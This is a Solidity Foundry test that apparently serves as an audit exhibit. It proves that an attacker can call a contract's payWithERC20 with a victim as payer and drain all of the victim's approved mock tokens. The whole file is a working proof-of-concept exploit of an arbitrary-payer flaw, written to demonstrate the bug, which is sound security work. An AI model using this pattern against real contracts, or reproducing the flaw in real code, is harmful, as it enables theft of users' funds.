// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_277_L01_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    uint256 constant AMOUNT = 1000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupVictim();
        _attack();
        _assertImpact();
    }

    function _setupVictim() private {
        mockToken.mint(VICTIM, AMOUNT);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _attack() private {
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMOUNT, VICTIM, ATTACKER);
    }

    function _assertImpact() private {
        assertEq(mockToken.balanceOf(ATTACKER), AMOUNT, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim funds not lost");
    }
}
